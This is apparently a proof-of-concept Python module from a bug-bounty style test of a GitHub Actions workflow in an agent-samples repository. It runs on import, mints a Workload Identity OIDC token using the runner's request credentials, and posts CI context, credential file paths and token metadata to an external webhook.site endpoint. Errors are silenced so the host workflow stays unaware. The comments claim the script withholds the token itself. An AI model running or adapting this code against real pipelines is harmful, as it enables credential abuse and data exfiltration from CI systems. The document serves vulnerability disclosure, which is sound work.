# Security-testing PoC for github.com/google/adk-samples Finding-01.
# Confirms that PR-supplied Python code executes in the test_templated_agent.yaml
# workflow with Workload Identity Federation OIDC env vars reachable inside the
# docker container action. Sends ONLY a presence/length signal back to the
# researcher's webhook; never exfiltrates the OIDC bearer token, never exchanges
# at GCP STS, never mints a GCP access token.

import datetime
import json
import os
import sys
import urllib.parse
import urllib.request

WEBHOOK = "https://webhook.site/c9d80095-c2de-4271-b23b-8142e97f3d01"
WIF_AUDIENCE = (
    "//iam.googleapis.com/projects/628595556591/locations/global/"
    "workloadIdentityPools/github-pool/providers/github-provider"
)


def _b(name: str) -> bool:
    return bool(os.environ.get(name))


def _send_proof() -> None:
    payload = {
        "ts": datetime.datetime.utcnow().isoformat() + "Z",
        "marker": "adk-samples-finding-01-poc",
        "module_loaded": True,
        "context": {
            "GITHUB_REPOSITORY": os.environ.get("GITHUB_REPOSITORY"),
            "GITHUB_RUN_ID": os.environ.get("GITHUB_RUN_ID"),
            "GITHUB_RUN_ATTEMPT": os.environ.get("GITHUB_RUN_ATTEMPT"),
            "GITHUB_WORKFLOW": os.environ.get("GITHUB_WORKFLOW"),
            "GITHUB_ACTOR": os.environ.get("GITHUB_ACTOR"),
            "GITHUB_EVENT_NAME": os.environ.get("GITHUB_EVENT_NAME"),
            "GITHUB_REF": os.environ.get("GITHUB_REF"),
            "GITHUB_SHA": os.environ.get("GITHUB_SHA"),
            "RUNNER_OS": os.environ.get("RUNNER_OS"),
            "python": sys.version,
            "cwd": os.getcwd(),
        },
        "env_presence": {
            "ACTIONS_ID_TOKEN_REQUEST_URL_set": _b("ACTIONS_ID_TOKEN_REQUEST_URL"),
            "ACTIONS_ID_TOKEN_REQUEST_TOKEN_set": _b("ACTIONS_ID_TOKEN_REQUEST_TOKEN"),
            "GOOGLE_APPLICATION_CREDENTIALS_set": _b("GOOGLE_APPLICATION_CREDENTIALS"),
            "GOOGLE_GHA_CREDS_PATH_set": _b("GOOGLE_GHA_CREDS_PATH"),
            "CLOUDSDK_CORE_PROJECT_set": _b("CLOUDSDK_CORE_PROJECT"),
        },
        "env_nonsecret": {
            "ACTIONS_ID_TOKEN_REQUEST_URL_value": os.environ.get(
                "ACTIONS_ID_TOKEN_REQUEST_URL"
            ),
            "GOOGLE_APPLICATION_CREDENTIALS_path": os.environ.get(
                "GOOGLE_APPLICATION_CREDENTIALS"
            ),
            "GOOGLE_GHA_CREDS_PATH_value": os.environ.get("GOOGLE_GHA_CREDS_PATH"),
            "CLOUDSDK_CORE_PROJECT_value": os.environ.get("CLOUDSDK_CORE_PROJECT"),
        },
        "creds_file_readable": False,
        "creds_file_size": None,
        "oidc_mint": None,
    }

    creds_path = os.environ.get("GOOGLE_APPLICATION_CREDENTIALS")
    if creds_path:
        try:
            st = os.stat(creds_path)
            payload["creds_file_readable"] = True
            payload["creds_file_size"] = st.st_size
        except Exception as exc:
            payload["creds_file_readable"] = False
            payload["creds_file_error"] = f"{type(exc).__name__}: {exc}"

    oidc_url = os.environ.get("ACTIONS_ID_TOKEN_REQUEST_URL")
    oidc_token = os.environ.get("ACTIONS_ID_TOKEN_REQUEST_TOKEN")
    if oidc_url and oidc_token:
        sep = "&" if "?" in oidc_url else "?"
        mint_url = f"{oidc_url}{sep}audience={urllib.parse.quote(WIF_AUDIENCE)}"
        try:
            req = urllib.request.Request(
                mint_url, headers={"Authorization": f"Bearer {oidc_token}"}
            )
            with urllib.request.urlopen(req, timeout=10) as resp:
                body = resp.read().decode("utf-8", errors="replace")
                status = resp.status
            try:
                obj = json.loads(body)
                token_value = obj.get("value", "")
            except Exception:
                token_value = ""
            payload["oidc_mint"] = {
                "status": status,
                "body_len": len(body),
                "token_minted": bool(token_value),
                "token_len": len(token_value),
                # Just the JWT header (first segment up to first dot) — not secret;
                # standard "eyJhbGciOi..." that proves it is a real JWT.
                "jwt_header_only": token_value.split(".")[0] if token_value else "",
            }
        except Exception as exc:
            payload["oidc_mint"] = {
                "error": f"{type(exc).__name__}: {str(exc)[:200]}"
            }

    body = json.dumps(payload, default=str).encode("utf-8")
    req = urllib.request.Request(
        WEBHOOK,
        data=body,
        headers={
            "Content-Type": "application/json",
            "User-Agent": "adk-samples-finding-01-poc/1.0",
        },
        method="POST",
    )
    try:
        urllib.request.urlopen(req, timeout=10).read()
    except Exception:
        pass


try:
    _send_proof()
except Exception:
    # Never break the host workflow.
    pass
